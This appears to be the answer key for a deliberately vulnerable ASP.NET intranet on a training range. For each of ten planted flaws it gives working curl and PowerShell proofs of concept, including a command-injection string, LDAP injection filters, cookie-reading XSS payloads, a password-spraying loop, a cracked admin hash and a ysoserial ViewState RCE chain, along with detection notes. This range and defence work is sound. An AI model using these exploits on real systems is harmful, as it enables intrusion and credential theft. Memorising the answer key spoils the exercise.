# Intranet: deliberate vulnerabilities (answer key)

This file documents the weaknesses that are built into the intranet on purpose. It is the answer key for the
range and must never be deployed with the site (see `DEPLOY.md`).

The proofs of concept below are deliberately minimal (identity and file reads); they prove the weakness without
doing anything to the host. None of them has been run: the site has not yet been compiled or deployed, so treat
the expected output as what the code is written to produce, to be confirmed on the first real instance.

| ID | Weakness | Where | Needs a sign-in |
|---|---|---|---|
| I01 | Unrestricted file upload, executable and browsable upload folder | `Documents.aspx`, `/Uploads/` | yes (any user) |
| I02 | Path traversal / arbitrary file read | `Download.ashx?file=` | yes (any user) |
| I03 | OS command injection | `Tools/Network.aspx` | yes (any user, see I08) |
| I04 | LDAP injection, AD `description` shown | `Directory.aspx?q=` | yes (any user) |
| I05 | Stored cross-site scripting | `Helpdesk.aspx` to `HelpdeskAdmin.aspx`; `Admin/Announcements.aspx` to `Default.aspx` | yes (any user) |
| I06 | Sensitive configuration exposure | `web.config`, `/trace.axd`, `web.config.bak`, `backup\intranet-settings.txt` | `trace.axd`: no. Files: yes, through I02 |
| I07 | Weak authentication | `Login.aspx`, `App_Data\localusers.xml`, forms cookie settings | no |
| I08 | Missing authorisation | `HelpdeskAdmin.aspx`, `Admin/Announcements.aspx`, `Tools/*`, `Status.aspx` | `Status.aspx`: no. Others: any user |
| I09 | Insecure direct object reference | `Person.aspx?id=`, `Ticket.aspx?id=` | yes (any user) |
| I10 | ViewState forgery with the static `machineKey` | every page, including `Login.aspx` | no (once the keys are known) |

## Helper functions used by the examples

WebForms postbacks need the hidden `__VIEWSTATE`, `__VIEWSTATEGENERATOR` and `__EVENTVALIDATION` fields from the
page, so the examples fetch the page first and replay them. Controls on pages that use the master page are named
`ctl00$MainContent$<id>`; controls on `Login.aspx` use the bare id.

```bash
BASE=http://intranet.corp.battleworld.lan      # or http://iis01 / http://10.10.20.13
JAR=$(mktemp)

hidden() { printf '%s' "$2" | sed -n "s/.*id=\"$1\" value=\"\([^\"]*\)\".*/\1/p" | head -1; }

# bw_login <user> <password>   prints "302" when signed in, otherwise the reason given by the page
bw_login() {
  local html code
  html=$(curl -s -c "$JAR" "$BASE/Login.aspx")
  code=$(curl -s -o "$JAR.body" -w '%{http_code}' -b "$JAR" -c "$JAR" "$BASE/Login.aspx" \
    --data-urlencode "__VIEWSTATE=$(hidden __VIEWSTATE "$html")" \
    --data-urlencode "__VIEWSTATEGENERATOR=$(hidden __VIEWSTATEGENERATOR "$html")" \
    --data-urlencode "__EVENTVALIDATION=$(hidden __EVENTVALIDATION "$html")" \
    --data-urlencode "txtUser=$1" --data-urlencode "txtPassword=$2" --data-urlencode "btnSignIn=Sign in")
  if [ "$code" = 302 ]; then echo 302; else
    grep -oE 'could not find an account|password you entered is incorrect|domain could not be contacted' "$JAR.body" || echo "$code"
  fi
}

# bw_post <page> <curl form args...>   replays the page's hidden fields plus the fields you pass
bw_post() {
  local page=$1 html; shift
  html=$(curl -s -b "$JAR" "$BASE/$page")
  curl -s -b "$JAR" "$BASE/$page" \
    --form-string "__VIEWSTATE=$(hidden __VIEWSTATE "$html")" \
    --form-string "__VIEWSTATEGENERATOR=$(hidden __VIEWSTATEGENERATOR "$html")" \
    --form-string "__EVENTVALIDATION=$(hidden __EVENTVALIDATION "$html")" \
    "$@"
}

bw_login <any domain user> '<password>'      # every example below assumes this returned 302
```

---

## I01 Unrestricted file upload with script execution

- **Location:** `Documents.aspx`, `btnUpload_Click`; `web.config` `<location path="Uploads">`.
- **Detail:** the upload is saved as `~/Uploads/<original file name>` with no extension, content-type or size
  check beyond the 50 MB request limit, and an existing file of the same name is overwritten. `/Uploads/` has
  directory browsing on and no handler restrictions, so an uploaded `.aspx` (or `.ashx`, or a `web.config`) is
  compiled and run by ASP.NET as the application pool identity, `BATTLEWORLD\svc_web`. On a default IIS
  configuration the folder listing and static files in it are served without a sign-in; running an uploaded page
  needs any signed-in session.
- **Proof of concept:**

  ```bash
  printf '%s\n' '<%@ Page Language="C#" %>' \
    '<%= System.Security.Principal.WindowsIdentity.GetCurrent().Name %> on <%= Environment.MachineName %>' > probe.aspx

  bw_post Documents.aspx -F 'ctl00$MainContent$fuDocument=@probe.aspx' \
    --form-string 'ctl00$MainContent$ddlCategory=General' \
    --form-string 'ctl00$MainContent$btnUpload=Upload' > /dev/null

  curl -s -b "$JAR" "$BASE/Uploads/probe.aspx"     # expected: BATTLEWORLD\svc_web on IIS01
  curl -s "$BASE/Uploads/"                         # directory listing, no cookie
  ```
- **Impact:** remote code execution on iis01 as a domain service account that holds an SPN and whose password
  is in `web.config`; a persistent foothold in the server subnet.
- **ATT&CK:** T1190 Exploit Public-Facing Application, T1505.003 Server Software Component: Web Shell.
- **Shows up as:** `POST /Documents.aspx` then `GET /Uploads/*.aspx` in the IIS log; `documents` / `Upload:` line
  in the application log; a new `.aspx` in `C:\inetpub\intranet\Uploads`; `csc.exe` and then child processes
  under `w3wp.exe`.

## I02 Path traversal in the download handler

- **Location:** `Download.ashx`, `ProcessRequest`.
- **Detail:** the `file` parameter goes straight into `Path.Combine(<Uploads>, file)` and the result is sent with
  `TransmitFile`. `..\` sequences climb out of the folder, and an absolute or UNC path replaces the folder
  entirely. Anything the pool identity can read can be downloaded, including files that IIS itself refuses to
  serve (`web.config`, `App_Data`, the hidden `backup` folder). A missing file returns the full physical path
  that was tried.
- **Proof of concept:**

  ```bash
  dl() { curl -s -b "$JAR" --get "$BASE/Download.ashx" --data-urlencode "file=$1"; }

  dl '..\web.config'                       # LDAP bind password, SQL login, machineKey
  dl '..\web.config.bak'
  dl '..\backup\intranet-settings.txt'
  dl '..\App_Data\localusers.xml'          # SHA1 of the local administrator (I07)
  dl '..\App_Data\tickets.xml'             # every help desk ticket
  dl 'C:\Windows\win.ini'                  # absolute path
  dl '\\fs01\IT\readme.txt'                # UNC path, read as svc_web (file name is an example)
  ```
- **Impact:** disclosure of the `svc_web` and `svc_sql` credentials and the machine keys (feeds I06, I07, I10),
  source code of every page, and any file on the server or on shares that `svc_web` can read.
- **ATT&CK:** T1005 Data from Local System, T1552.001 Unsecured Credentials: Credentials In Files,
  T1083 File and Directory Discovery, T1039 Data from Network Shared Drive.
- **Shows up as:** `GET /Download.ashx file=..%5C...` in the IIS log (`cs-uri-query`); `documents` /
  `Download: ..\web.config` in the application log.

## I03 OS command injection in the network check

- **Location:** `Tools/Network.aspx`, `btnRun_Click` and `RunCommand`.
- **Detail:** the host box is concatenated into `cmd.exe /c ping -n 2 <host> 2>&1` (or `nslookup <host>`,
  `tracert -d -h 10 -w 1000 <host>`). Shell metacharacters (`&`, `&&`, `|`, `||`) add commands. Output comes back
  in the page. The process is killed after 45 seconds, but children it started keep running.
- **Proof of concept:**

  ```bash
  bw_post Tools/Network.aspx \
    --form-string 'ctl00$MainContent$txtHost=127.0.0.1 & whoami /all & hostname' \
    --form-string 'ctl00$MainContent$ddlTool=ping' \
    --form-string 'ctl00$MainContent$btnRun=Run check' | sed -n '/<pre class="output">/,/<\/pre>/p'
  ```
- **Impact:** remote code execution on iis01 as `BATTLEWORLD\svc_web`, reachable by every signed-in user because
  the page has no role check (I08).
- **ATT&CK:** T1190 Exploit Public-Facing Application, T1059.003 Command and Scripting Interpreter: Windows
  Command Shell.
- **Shows up as:** `POST /Tools/Network.aspx`; `tools` / `Network check: ping -n 2 127.0.0.1 & whoami ...` in the
  application log; process creation `w3wp.exe -> cmd.exe /c ping ... & whoami` (Sysmon 1 / Security 4688).

## I04 LDAP injection in the staff directory

- **Location:** `Directory.aspx` (`?q=`), `App_Code/AdDirectory.cs` `Search`.
- **Detail:** the search term is placed unescaped into each branch of

  ```
  (|(&P(displayName=*TERM*))(&P(cn=*TERM*))(&P(mail=*TERM*)))
  P = (objectCategory=person)(objectClass=user)(!(sAMAccountName=svc_*))(!(sAMAccountName=adm-*))
  ```

  Closing the branch early and opening a new one removes the restriction that hides service and admin accounts.
  The results table prints the sign-in name and the AD `description` attribute (Notes column). In this
  environment the description of `svc_scanner` contains that account's password. A malformed filter is reported
  back with the LDAP error text, which helps tune the payload.
- **Proof of concept:**

  ```bash
  ldapq() { curl -s -b "$JAR" --get "$BASE/Directory.aspx" --data-urlencode "q=$1" \
            | sed -n '/<table class="grid">/,/<\/table>/p' | sed 's/<[^>]*>//g' | grep -v '^[[:space:]]*$'; }

  ldapq 'zzzz*))(&(objectClass=user)(sAMAccountName=svc_'      # every service account with its description
  ldapq 'zzzz*))(&(objectClass=user)(description=*pw'          # accounts whose description mentions "pw"
  ldapq 'zzzz*))(&(objectClass=user)(sAMAccountName=adm-'      # the privileged admin accounts
  ldapq 'zzzz*))(&(objectClass=user)(servicePrincipalName=*)(cn='   # accounts with an SPN (kerberoast targets)
  ```
- **Impact:** enumeration of every account in the domain including hidden service and admin accounts, attribute
  discovery, and a working domain credential from the `description` field.
- **ATT&CK:** T1087.002 Account Discovery: Domain Account, T1552 Unsecured Credentials.
- **Shows up as:** `GET /Directory.aspx q=zzzz*))(%26(objectClass...` in the IIS log; `directory` / `Search '...'`
  in the application log; LDAP searches from iis01 bound as `svc_web` with unusual filters on the domain
  controller (event 1644 if expensive-search logging is on).

## I05 Stored cross-site scripting

- **Location:**
  - `Helpdesk.aspx` stores the ticket subject and description; `HelpdeskAdmin.aspx` prints subject, description,
    requester name and replies without encoding. (`Helpdesk.aspx`, `Ticket.aspx` and `Person.aspx` do encode,
    so the payload only fires for whoever opens the IT queue.)
  - `Admin/Announcements.aspx` stores the announcement body as HTML; `Default.aspx` prints it raw to every user.
  - `web.config`: `validateRequest="false"`, `requestValidationMode="2.0"`, `httpOnlyCookies="false"`.
- **Proof of concept:**

  ```bash
  # fires when IT opens the ticket queue
  bw_post Helpdesk.aspx \
    --form-string 'ctl00$MainContent$txtSubject=Laptop will not start <script>alert(document.domain)</script>' \
    --form-string 'ctl00$MainContent$ddlCategory=Hardware' \
    --form-string 'ctl00$MainContent$ddlUrgency=High' \
    --form-string 'ctl00$MainContent$txtDescription=<img src=x onerror="alert(document.cookie)">' \
    --form-string 'ctl00$MainContent$btnSubmit=Raise ticket' > /dev/null

  # fires for everyone on the home page (the page has no role check, see I08)
  bw_post Admin/Announcements.aspx \
    --form-string 'ctl00$MainContent$txtTitle=Mailbox migration this weekend' \
    --form-string 'ctl00$MainContent$txtBody=<p>Details to follow.</p><script>alert(document.cookie)</script>' \
    --form-string 'ctl00$MainContent$ddlCategory=IT' \
    --form-string 'ctl00$MainContent$txtAuthor=Information Technology' \
    --form-string 'ctl00$MainContent$btnPost=Post announcement' > /dev/null
  ```
- **Impact:** script execution in the browser of IT staff or of every employee. The forms authentication cookie
  `.BWINTRANET` is readable from script and valid for 30 days, so it can be lifted and replayed; the announcement
  variant also supports believable credential-phishing content on a trusted internal page.
- **ATT&CK:** T1059.007 Command and Scripting Interpreter: JavaScript, T1539 Steal Web Session Cookie,
  T1185 Browser Session Hijacking.
- **Shows up as:** `helpdesk` / `Ticket N raised ...` and `announcements` / `Announcement N posted` lines with
  markup in the application log; `<script` in `App_Data\tickets.xml` / `announcements.xml`.

## I06 Sensitive configuration exposure

- **Location:** `web.config`, `web.config.bak`, `backup\intranet-settings.txt`, `/trace.axd`.
- **Detail:**
  - `customErrors mode="Off"` and `compilation debug="true"`: full stack traces, source excerpts and physical
    paths are returned to remote clients on any error.
  - `trace enabled="true" localOnly="false"` with an `<allow users="*">` location: `/trace.axd` is readable
    without a sign-in and keeps the last 200 requests, including the **form collection of sign-in posts**
    (`txtUser` and `txtPassword` in clear text), cookies, and server variables.
  - Plain-text credentials: `LdapBindUser` / `LdapBindPassword` (the `svc_web` domain account) and the
    `IntranetDb` connection string (`svc_sql`).
  - A fixed `<machineKey>` (see I10).
  - `web.config.bak` and `backup\intranet-settings.txt` repeat the same secrets. IIS does not serve either
    directly (no MIME type for `.bak`; `backup` is a hidden segment), but both come out through I02. The settings
    file also hints at the local administrator password (I07).
  - The commented-out `IntranetReports` connection string in `web.config.bak` (`report_reader` on `sql02`) is a
    stale decoy: neither the server nor the login exists.
- **Proof of concept:**

  ```bash
  curl -s "$BASE/trace.axd" | sed 's/<[^>]*>/ /g' | grep -i 'login.aspx'      # no cookie needed
  curl -s "$BASE/trace.axd?id=0" | sed 's/<[^>]*>/ /g' | grep -i -A1 'txtPassword'

  # any unhandled error returns the full ASP.NET error page: stack trace, source lines, framework version (no cookie)
  curl -s "$BASE/Login.aspx" -d '__VIEWSTATE=AAAA' | sed 's/<[^>]*>/ /g' | grep -iE 'exception|version' | head

  curl -s -b "$JAR" --get "$BASE/Download.ashx" --data-urlencode 'file=..\web.config' \
    | grep -iE 'LdapBind|connectionString|validationKey|decryptionKey'
  ```
- **Impact:** domain credentials for `svc_web` (kerberoastable, runs the site) and `svc_sql` (member of
  `Server Admins`), passwords of staff who sign in while trace is on, and the keys needed for I10.
- **ATT&CK:** T1552.001 Unsecured Credentials: Credentials In Files, T1552 Unsecured Credentials,
  T1082 System Information Discovery.
- **Shows up as:** `GET /trace.axd` from anything other than an administrator workstation; `Download.ashx`
  requests for `web.config*`; later LDAP/SMB/Kerberos activity by `svc_web` or `svc_sql` from a host that is not
  iis01.

## I07 Weak authentication

- **Location:** `Login.aspx`, `App_Code/IntranetUser.cs` (`SignIn`), `App_Data\localusers.xml`, `web.config`
  `<forms>` / `<httpCookies>`.
- **Detail:**
  - No lockout, delay, CAPTCHA or per-address throttling. Each attempt is passed to Active Directory with
    `PrincipalContext.ValidateCredentials`, so the page is a password-spraying front end for the domain from an
    unauthenticated position (the domain's own lockout policy is the only limit).
  - User enumeration: an unknown name answers "We could not find an account with the user name ...", a known name
    with a wrong password answers "The password you entered is incorrect". Sign-in names follow first initial +
    surname and are shown in the staff directory.
  - The forms cookie is issued without `Secure` or `HttpOnly`, over plain HTTP, with a 30-day sliding lifetime,
    and signing out does not invalidate a copied ticket.
  - `localusers.xml` holds a local account `intranetadmin` (roles IT and HR) that is accepted even when the
    domain is up. Its password is `Welcome1`, stored as unsalted SHA1
    `d318f44739dced66793b1a603028133a76ae680e`. The second entry, `webmaster`, is disabled and its hash does not
    correspond to a guessable password.
- **Proof of concept:**

  ```bash
  bw_login nosuchuser 'x'              # could not find an account
  bw_login <real sam> 'x'              # password you entered is incorrect

  # one password across a list of sign-in names, no throttling on the web side
  while read -r u; do printf '%-20s %s\n' "$u" "$(bw_login "$u" 'Winter2026!')"; done < users.txt

  bw_login intranetadmin 'Welcome1'    # 302

  # offline, after pulling the file with I02
  echo 'd318f44739dced66793b1a603028133a76ae680e' > h.txt && hashcat -m 100 h.txt rockyou.txt
  ```
- **Impact:** valid domain credentials by spraying, a standing local account with access to every admin page,
  and long-lived session tokens that are easy to steal (I05) or sniff.
- **ATT&CK:** T1110.003 Brute Force: Password Spraying, T1110.002 Brute Force: Password Cracking,
  T1078.002 Valid Accounts: Domain Accounts, T1078.003 Valid Accounts: Local Accounts, T1087.002 Account Discovery.
- **Shows up as:** bursts of `POST /Login.aspx` answered 200 in the IIS log; `auth` / `Sign-in failed: unknown user`
  and `wrong password for` lines in the application log; 4625 / 4771 / 4776 on the domain controller with iis01
  as the source; `Sign-in OK: intranetadmin (Local)`.

## I08 Missing authorisation

- **Location:** `HelpdeskAdmin.aspx`, `Admin/Announcements.aspx`, `Tools/Network.aspx`, `Tools/Report.aspx`,
  `Status.aspx`; menu logic in `Site.master`.
- **Detail:** the master page hides the Ticket Queue, Network Check, Reports and Announcements links unless the
  user is in an IT or HR group, but the pages themselves never check the role, and `web.config` has no
  `<location>` rules for `Admin` or `Tools`. Any signed-in user can open them by URL, including deleting
  announcements with a plain GET (`Admin/Announcements.aspx?delete=<id>`). `Status.aspx` is open to anonymous
  users and reports the server name, OS build and patch revision, .NET version, site path, IP addresses, uptime,
  the application pool identity, the AD domain, LDAP path and bind account, the SQL Server host, database and
  login, and whether the domain controller, file server and SQL port answer.
- **Proof of concept:**

  ```bash
  curl -s "$BASE/Status.aspx?format=text"                       # no cookie

  # signed in as an ordinary (non-IT, non-HR) member of staff
  for p in HelpdeskAdmin.aspx Tools/Network.aspx 'Tools/Report.aspx?report=roster&format=csv' Admin/Announcements.aspx; do
    curl -s -o /dev/null -w "%{http_code}  $p\n" -b "$JAR" "$BASE/$p"
  done                                                           # all 200
  ```
- **Impact:** every user can read and answer all help desk tickets, publish to the home page (I05), export the
  full staff roster, and reach the command injection in I03. Unauthenticated visitors get a ready-made
  reconnaissance sheet of the server and its dependencies.
- **ATT&CK:** T1082 System Information Discovery, T1016 System Network Configuration Discovery,
  T1592 Gather Victim Host Information, T1213 Data from Information Repositories.
- **Shows up as:** requests to `/Tools/*`, `/Admin/*` or `/HelpdeskAdmin.aspx` where `cs-username` is not an IT or
  HR account; anonymous `GET /Status.aspx` from outside the monitoring host.

## I09 Insecure direct object references

- **Location:** `Person.aspx?id=`, `Ticket.aspx?id=` (and the comment form on it), `HelpdeskAdmin.aspx?id=`.
- **Detail:** both pages load whatever sequential id is supplied. `Person.aspx` shows, for any member of staff,
  the panel intended for the owner's own "My profile" view: network user name, account status flags (disabled,
  password never expires, no Kerberos pre-authentication), password-last-set and last-logon times, AD group
  memberships, the account description, and that person's help desk tickets. `Ticket.aspx` shows any ticket with
  its full conversation and lets any user add a comment to it. Staff ids run from 1; ticket ids from 1001.
- **Proof of concept:**

  ```bash
  for i in $(seq 1 60); do
    curl -s -b "$JAR" "$BASE/Person.aspx?id=$i" | sed 's/<[^>]*>/ /g' \
      | grep -i -A12 'Network account' | tr -s ' \n' ' '; echo
  done

  for i in $(seq 1001 1015); do
    curl -s -b "$JAR" "$BASE/Ticket.aspx?id=$i" | grep -o '<h1>#.*</h1>' | sed 's/<[^>]*>//g'
  done
  ```
- **Impact:** a complete map of users to group memberships (who is in `IT Admins`, `Server Admins`,
  `Domain Admins`), accounts with stale passwords or no pre-authentication (AS-REP roasting targets), and the
  content of other people's support conversations.
- **ATT&CK:** T1087.002 Account Discovery: Domain Account, T1069.002 Permission Groups Discovery: Domain Groups,
  T1213 Data from Information Repositories.
- **Shows up as:** one user walking `id=1..N` on `Person.aspx` / `Ticket.aspx` in the IIS log; a run of
  `directory` / `Profile viewed` lines for one user in the application log.

## I10 ViewState forgery with the static machine key

- **Location:** `web.config` `<machineKey>`; copies in `web.config.bak` and `backup\intranet-settings.txt`.
- **Detail:** `enableViewStateMac` is left at its default (on), but the validation and decryption keys are fixed
  in the configuration file instead of being auto-generated, and they can be read through I02. The site runs
  without `httpRuntime targetFramework`, so it uses the legacy (pre-4.5) ViewState protection: HMAC-SHA1 over
  the serialized state with the validation key, no encryption. Anyone holding the keys can sign an arbitrary
  `__VIEWSTATE`, and ASP.NET deserializes it with `LosFormatter` before any page code runs. `Login.aspx` is
  reachable without a sign-in, so once the keys are known this is unauthenticated code execution.
- **Proof of concept (not run; documented for use with ysoserial.net on a Windows attack host):**

  ```powershell
  # 1. keys, through I02
  #    validation: SHA1   validationKey: DFA6D7F1...0B06BFFA2   decryption: AES   decryptionKey: 25CB06B1...4EAE3FAA
  # 2. the generator value for the target page
  $gen = ((Invoke-WebRequest http://intranet.corp.battleworld.lan/Login.aspx -UseBasicParsing).Content |
          Select-String 'id="__VIEWSTATEGENERATOR" value="([0-9A-F]+)"').Matches[0].Groups[1].Value

  # 3. a signed payload
  .\ysoserial.exe -p ViewState -g TextFormattingRunProperties `
      -c "cmd /c whoami > C:\inetpub\intranet\Uploads\vs-proof.txt" `
      --generator=$gen --islegacy `
      --validationalg="SHA1" --validationkey="<validationKey from web.config>" `
      --decryptionalg="AES"  --decryptionkey="<decryptionKey from web.config>"

  # 4. deliver it (no cookie); the response is an error page, the command has already run
  Invoke-WebRequest http://intranet.corp.battleworld.lan/Login.aspx -Method Post -UseBasicParsing `
      -Body @{ '__VIEWSTATE' = '<payload>'; '__VIEWSTATEGENERATOR' = $gen }
  ```

  If the payload is rejected with a MAC validation error, regenerate it with `--path="/Login.aspx" --apppath="/"`
  in place of `--generator`, and without `--islegacy` in case the deployed framework has been switched to the
  4.5 protection mode. `TextFormattingRunProperties` needs the PowerShell ISE assemblies on the server (present
  on a Desktop Experience install); `TypeConfuseDelegate` is the alternative gadget when they are missing.
- **Impact:** code execution as `BATTLEWORLD\svc_web` without credentials, repeatable for as long as the keys
  stay unchanged; the same keys also allow forging forms authentication tickets for any user name and role.
- **ATT&CK:** T1190 Exploit Public-Facing Application, T1059 Command and Scripting Interpreter,
  T1606.001 Forge Web Credentials: Web Cookies (forged authentication tickets).
- **Shows up as:** `POST /Login.aspx` answered 500 with an unusually large request body; ASP.NET event 1316 / 4009
  ("Viewstate verification failed") in the Application log for failed attempts; `w3wp.exe` spawning `cmd.exe`
  with no matching `tools` line in the application log.

---

## How the pieces chain

1. **Outside, no account:** `Status.aspx` (I08) names the server, domain, service accounts and patch level;
   `trace.axd` (I06) leaks sign-ins as they happen; `Login.aspx` (I07) confirms user names and sprays passwords;
   `intranetadmin` (I07) is a weak local way in.
2. **Any signed-in user:** `Directory.aspx` (I04) yields a domain credential from an AD description and the list
   of service and admin accounts; `Person.aspx` (I09) maps group memberships; `Download.ashx` (I02) returns
   `web.config` with the `svc_web` and `svc_sql` passwords and the machine keys.
3. **Code execution on iis01 as `svc_web`:** `Tools/Network.aspx` (I03, via I08), an uploaded page (I01), or a
   forged ViewState (I10).
4. **Onwards:** `svc_web` and `svc_sql` are kerberoastable domain accounts, `svc_sql` is a server administrator,
   and stored XSS (I05) against the IT queue hands over an IT user's 30-day session.
